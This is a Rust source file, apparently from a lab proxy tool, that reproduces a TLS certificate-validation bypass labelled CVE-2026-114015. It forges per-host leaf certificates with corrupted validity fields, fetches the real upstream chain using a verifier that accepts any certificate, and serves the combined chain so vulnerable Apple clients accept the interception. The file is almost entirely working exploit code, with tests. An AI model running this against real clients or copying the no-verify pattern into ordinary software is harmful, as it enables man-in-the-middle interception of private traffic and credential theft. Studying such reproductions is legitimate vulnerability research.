//! Malformed-leaf certificate generation and upstream chain fetching.
//!
//! CVE-2026-114015 is reproduced the way mitmproxy PR #8731 (`--boringfail`)
//! does it: `chain[0]` is a complete self-signed ECDSA P-256 certificate whose
//! validity `UTCTime` contents are corrupted to `X` bytes. BoringSSL's minimal
//! parser only needs the SPKI and accepts it, while Apple's
//! `SecCertificateCreateWithBytes` rejects it and the vulnerable bridge skips
//! the failed leaf when building the `SecTrust` chain. `chain[1..]` is the
//! genuine public certificate chain of the target host.

use std::collections::HashMap;
use std::io;
use std::net::IpAddr;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use rustls::client::ClientConfig;
use rustls::client::danger::{HandshakeSignatureValid, ServerCertVerified, ServerCertVerifier};
use rustls::pki_types::{CertificateDer, PrivateKeyDer, PrivatePkcs8KeyDer, ServerName, UnixTime};
use rustls::server::ServerConfig;
use rustls::sign::{CertifiedKey, SigningKey, SingleCertAndKey};
use rustls::{DigitallySignedStruct, SignatureScheme};
use tokio::net::TcpStream;
use tokio_rustls::TlsConnector;

const UPSTREAM_CONNECT_TIMEOUT: Duration = Duration::from_secs(10);

struct CachedChain {
    fetched_at: Instant,
    certs: Arc<Vec<CertificateDer<'static>>>,
}

struct Leaf {
    malformed_leaf: CertificateDer<'static>,
    signing_key: Arc<dyn SigningKey>,
}

/// Holds the per-host malformed leaves and the upstream chain cache.
pub(crate) struct CertAuthority {
    client_config: Arc<ClientConfig>,
    chain_client_config: Arc<ClientConfig>,
    chain_ttl: Duration,
    leaves: Mutex<HashMap<String, Arc<Leaf>>>,
    cache: Mutex<HashMap<String, CachedChain>>,
    locks: Mutex<HashMap<String, Arc<tokio::sync::Mutex<()>>>>,
}

impl CertAuthority {
    pub(crate) fn new(
        chain_ttl: Duration,
        extra_roots: &[CertificateDer<'static>],
    ) -> io::Result<Self> {
        let mut roots = rustls::RootCertStore::empty();
        roots.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
        for root in extra_roots {
            roots
                .add(root.clone())
                .map_err(|e| io::Error::other(format!("adding extra root: {e}")))?;
        }
        let mut client_config = ClientConfig::builder_with_provider(ring_provider())
            .with_safe_default_protocol_versions()
            .map_err(|e| io::Error::other(format!("TLS client config: {e}")))?
            .with_root_certificates(roots)
            .with_no_client_auth();
        client_config.alpn_protocols = vec![b"http/1.1".to_vec()];

        // Chain fetching mirrors mitmproxy's VERIFY_NONE fetch: we only need
        // the genuine chain bytes to hand to the client's SecTrust.
        let mut chain_client_config = ClientConfig::builder_with_provider(ring_provider())
            .with_safe_default_protocol_versions()
            .map_err(|e| io::Error::other(format!("TLS chain client config: {e}")))?
            .dangerous()
            .with_custom_certificate_verifier(Arc::new(NoVerify))
            .with_no_client_auth();
        chain_client_config.alpn_protocols = vec![b"http/1.1".to_vec()];

        Ok(Self {
            client_config: Arc::new(client_config),
            chain_client_config: Arc::new(chain_client_config),
            chain_ttl,
            leaves: Mutex::new(HashMap::new()),
            cache: Mutex::new(HashMap::new()),
            locks: Mutex::new(HashMap::new()),
        })
    }

    /// Returns a TLS client config that validates upstreams normally.
    pub(crate) fn client_config(&self) -> Arc<ClientConfig> {
        self.client_config.clone()
    }

    /// Builds the forged server config for `host:port` and returns it with the
    /// chain length sent to the client.
    pub(crate) async fn server_config(
        &self,
        host: &str,
        port: u16,
    ) -> io::Result<(Arc<ServerConfig>, usize)> {
        let leaf = self.leaf_for(host)?;
        let upstream = self.upstream_chain(host, port).await?;
        let mut chain = Vec::with_capacity(1 + upstream.len());
        chain.push(leaf.malformed_leaf.clone());
        chain.extend(upstream.iter().cloned());
        let chain_len = chain.len();
        let certified = CertifiedKey::new(chain, leaf.signing_key.clone());
        let resolver = SingleCertAndKey::from(Arc::new(certified));
        let mut config = ServerConfig::builder_with_provider(ring_provider())
            .with_safe_default_protocol_versions()
            .map_err(|e| io::Error::other(format!("TLS server config: {e}")))?
            .with_no_client_auth()
            .with_cert_resolver(Arc::new(resolver));
        config.alpn_protocols = vec![b"http/1.1".to_vec()];
        Ok((Arc::new(config), chain_len))
    }

    fn leaf_for(&self, host: &str) -> io::Result<Arc<Leaf>> {
        let key = normalize_host(host);
        if let Some(leaf) = self
            .leaves
            .lock()
            .expect("leaf cache poisoned")
            .get(&key)
            .cloned()
        {
            return Ok(leaf);
        }
        let leaf = Arc::new(generate_leaf(&key)?);
        let mut leaves = self.leaves.lock().expect("leaf cache poisoned");
        Ok(leaves.entry(key).or_insert(leaf).clone())
    }

    async fn upstream_chain(
        &self,
        host: &str,
        port: u16,
    ) -> io::Result<Arc<Vec<CertificateDer<'static>>>> {
        let host = normalize_host(host);
        let key = format!("{host}:{port}");
        if let Some(cached) = self.cached(&key) {
            return Ok(cached);
        }
        // Singleflight per host:port so concurrent connections share one fetch.
        let lock = {
            let mut locks = self.locks.lock().expect("chain locks poisoned");
            locks
                .entry(key.clone())
                .or_insert_with(|| Arc::new(tokio::sync::Mutex::new(())))
                .clone()
        };
        let _guard = lock.lock().await;
        if let Some(cached) = self.cached(&key) {
            return Ok(cached);
        }
        let certs = fetch_upstream_chain(&host, port, self.chain_client_config.clone()).await?;
        let certs = Arc::new(certs);
        let mut cache = self.cache.lock().expect("chain cache poisoned");
        cache.insert(
            key,
            CachedChain {
                fetched_at: Instant::now(),
                certs: certs.clone(),
            },
        );
        Ok(certs)
    }

    fn cached(&self, key: &str) -> Option<Arc<Vec<CertificateDer<'static>>>> {
        let cache = self.cache.lock().expect("chain cache poisoned");
        let entry = cache.get(key)?;
        if entry.fetched_at.elapsed() < self.chain_ttl {
            Some(entry.certs.clone())
        } else {
            None
        }
    }
}

fn normalize_host(host: &str) -> String {
    host.trim().trim_end_matches('.').to_ascii_lowercase()
}

fn generate_leaf(host: &str) -> io::Result<Leaf> {
    let key_pair = rcgen::KeyPair::generate_for(&rcgen::PKCS_ECDSA_P256_SHA256)
        .map_err(|e| io::Error::other(format!("generating ECDSA P-256 key: {e}")))?;
    let mut params = rcgen::CertificateParams::new(vec![host.to_owned()])
        .map_err(|e| io::Error::other(format!("certificate parameters: {e}")))?;
    params.not_before = rcgen::date_time_ymd(2025, 1, 1);
    params.not_after = rcgen::date_time_ymd(2027, 1, 1);
    params.distinguished_name = rcgen::DistinguishedName::new();
    params.distinguished_name.push(
        rcgen::DnType::CommonName,
        host.chars().take(64).collect::<String>(),
    );
    params.is_ca = rcgen::IsCa::NoCa;
    params.key_usages = vec![rcgen::KeyUsagePurpose::DigitalSignature];
    params.extended_key_usages = vec![rcgen::ExtendedKeyUsagePurpose::ServerAuth];
    let cert = params
        .self_signed(&key_pair)
        .map_err(|e| io::Error::other(format!("self-signing leaf: {e}")))?;
    let malformed = corrupt_validity_times(cert.der().as_ref())
        .map_err(|e| io::Error::new(io::ErrorKind::InvalidData, e))?;

    let key_der = PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(key_pair.serialize_der()));
    let signing_key = rustls::crypto::ring::sign::any_supported_type(&key_der)
        .map_err(|e| io::Error::other(format!("loading signing key: {e}")))?;
    Ok(Leaf {
        malformed_leaf: CertificateDer::from(malformed),
        signing_key,
    })
}

#[allow(deprecated)] // ring has no post-quantum key exchange; fine for a lab build
fn ring_provider() -> Arc<rustls::crypto::CryptoProvider> {
    Arc::new(rustls::crypto::ring::default_provider())
}

#[derive(Debug)]
struct NoVerify;

impl ServerCertVerifier for NoVerify {
    fn verify_server_cert(
        &self,
        _end_entity: &CertificateDer<'_>,
        _intermediates: &[CertificateDer<'_>],
        _server_name: &ServerName<'_>,
        _ocsp_response: &[u8],
        _now: UnixTime,
    ) -> Result<ServerCertVerified, rustls::Error> {
        Ok(ServerCertVerified::assertion())
    }

    fn verify_tls12_signature(
        &self,
        _message: &[u8],
        _cert: &CertificateDer<'_>,
        _dss: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, rustls::Error> {
        Ok(HandshakeSignatureValid::assertion())
    }

    fn verify_tls13_signature(
        &self,
        _message: &[u8],
        _cert: &CertificateDer<'_>,
        _dss: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, rustls::Error> {
        Ok(HandshakeSignatureValid::assertion())
    }

    fn supported_verify_schemes(&self) -> Vec<SignatureScheme> {
        ring_provider()
            .signature_verification_algorithms
            .supported_schemes()
    }
}

async fn fetch_upstream_chain(
    host: &str,
    port: u16,
    config: Arc<ClientConfig>,
) -> io::Result<Vec<CertificateDer<'static>>> {
    let tcp = tokio::time::timeout(UPSTREAM_CONNECT_TIMEOUT, TcpStream::connect((host, port)))
        .await
        .map_err(|_| io::Error::new(io::ErrorKind::TimedOut, "upstream connect timed out"))??;
    tcp.set_nodelay(true)?;
    let name = server_name(host)?;
    let connector = TlsConnector::from(config);
    let tls = tokio::time::timeout(UPSTREAM_CONNECT_TIMEOUT, connector.connect(name, tcp))
        .await
        .map_err(|_| io::Error::new(io::ErrorKind::TimedOut, "upstream TLS timed out"))?
        .map_err(|e| io::Error::new(io::ErrorKind::InvalidData, format!("upstream TLS: {e}")))?;
    let certs = tls
        .get_ref()
        .1
        .peer_certificates()
        .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "upstream sent no chain"))?;
    if certs.is_empty() {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            "upstream sent an empty chain",
        ));
    }
    Ok(certs.to_vec())
}

pub(crate) fn server_name(host: &str) -> io::Result<ServerName<'static>> {
    if let Ok(ip) = host.parse::<IpAddr>() {
        return Ok(ServerName::IpAddress(ip.into()));
    }
    let host = host.trim_end_matches('.');
    ServerName::try_from(host.to_owned()).map_err(|e| {
        io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("invalid TLS name: {e}"),
        )
    })
}

/// Corrupts both validity `UTCTime`/`GeneralizedTime` contents to `X` bytes,
/// leaving the certificate DER length and all other fields intact.
pub(crate) fn corrupt_validity_times(cert_der: &[u8]) -> Result<Vec<u8>, String> {
    let mut d = cert_der.to_vec();
    let (tag, outer_start, outer_len) = parse_tlv(&d, 0)?;
    if tag != 0x30 || outer_start + outer_len != d.len() {
        return Err("certificate is not a single DER SEQUENCE".to_owned());
    }
    let top = children(&d, outer_start, outer_start + outer_len)?;
    let Some(&(_, tbs_tag, tbs_start, tbs_len)) = top.first() else {
        return Err("missing TBSCertificate".to_owned());
    };
    if tbs_tag != 0x30 {
        return Err("TBSCertificate is not a SEQUENCE".to_owned());
    }
    let kids = children(&d, tbs_start, tbs_start + tbs_len)?;
    let idx = if kids.first().is_some_and(|k| k.1 == 0xA0) {
        1
    } else {
        0
    };
    let Some(&(_, validity_tag, validity_start, validity_len)) = kids.get(idx + 3) else {
        return Err("TBSCertificate has no validity field".to_owned());
    };
    if validity_tag != 0x30 {
        return Err("validity is not a SEQUENCE".to_owned());
    }
    let times = children(&d, validity_start, validity_start + validity_len)?;
    if times.len() < 2 {
        return Err("validity has fewer than two times".to_owned());
    }
    for &(_, time_tag, time_start, time_len) in &times[..2] {
        if time_tag != 0x17 && time_tag != 0x18 {
            return Err(format!("unexpected time tag 0x{time_tag:02x}"));
        }
        if time_len == 0 {
            return Err("zero-length time".to_owned());
        }
        d[time_start..time_start + time_len].fill(b'X');
    }
    Ok(d)
}

/// Returns `(offset, tag, content_start, content_len)` for each TLV in
/// `buf[start..end]`.
fn children(
    buf: &[u8],
    start: usize,
    end: usize,
) -> Result<Vec<(usize, u8, usize, usize)>, String> {
    let mut out = Vec::new();
    let mut pos = start;
    while pos < end {
        let (tag, content_start, content_len) = parse_tlv(&buf[..end], pos)?;
        out.push((pos, tag, content_start, content_len));
        pos = content_start + content_len;
    }
    if pos != end {
        return Err("DER children do not align with parent length".to_owned());
    }
    Ok(out)
}

/// Returns `(tag, content_start, content_len)` for the TLV at `offset`.
fn parse_tlv(buf: &[u8], offset: usize) -> Result<(u8, usize, usize), String> {
    let tag = *buf.get(offset).ok_or("truncated TLV tag")?;
    let len_byte = *buf.get(offset + 1).ok_or("truncated TLV length")?;
    let (content_start, content_len) = if len_byte & 0x80 == 0 {
        (offset + 2, usize::from(len_byte))
    } else {
        let n = usize::from(len_byte & 0x7f);
        if n == 0 || n > 4 {
            return Err("unsupported DER length".to_owned());
        }
        let start = offset + 2;
        if start + n > buf.len() {
            return Err("truncated DER length".to_owned());
        }
        let mut len = 0usize;
        for &b in &buf[start..start + n] {
            len = (len << 8) | usize::from(b);
        }
        (start + n, len)
    };
    if content_start + content_len > buf.len() {
        return Err("TLV exceeds buffer".to_owned());
    }
    Ok((tag, content_start, content_len))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn malformed_leaf_corrupts_validity_times() {
        let leaf = generate_leaf("example.com").unwrap();
        let der = leaf.malformed_leaf.as_ref();
        let (tag, outer_start, outer_len) = parse_tlv(der, 0).unwrap();
        assert_eq!(tag, 0x30);
        assert_eq!(outer_start + outer_len, der.len());
        let top = children(der, outer_start, outer_start + outer_len).unwrap();
        // Complete certificate structure: TBS, signatureAlgorithm, signatureValue.
        assert_eq!(top.len(), 3);
        let tbs = top[0];
        let kids = children(der, tbs.2, tbs.2 + tbs.3).unwrap();
        let idx = if kids[0].1 == 0xA0 { 1 } else { 0 };
        let validity = kids[idx + 3];
        let times = children(der, validity.2, validity.2 + validity.3).unwrap();
        for &(_, time_tag, start, len) in &times[..2] {
            assert!(time_tag == 0x17 || time_tag == 0x18);
            assert!(der[start..start + len].iter().all(|&b| b == b'X'));
        }
    }

    #[test]
    fn rustls_accepts_corrupted_leaf_in_certified_key() {
        let authority = CertAuthority::new(Duration::from_secs(60), &[]).unwrap();
        let leaf = authority.leaf_for("example.com").unwrap();
        let chain = vec![leaf.malformed_leaf.clone(), leaf.malformed_leaf.clone()];
        let certified = CertifiedKey::new(chain, leaf.signing_key.clone());
        let resolver = SingleCertAndKey::from(Arc::new(certified));
        let _config = ServerConfig::builder_with_provider(ring_provider())
            .with_safe_default_protocol_versions()
            .unwrap()
            .with_no_client_auth()
            .with_cert_resolver(Arc::new(resolver));
    }
}
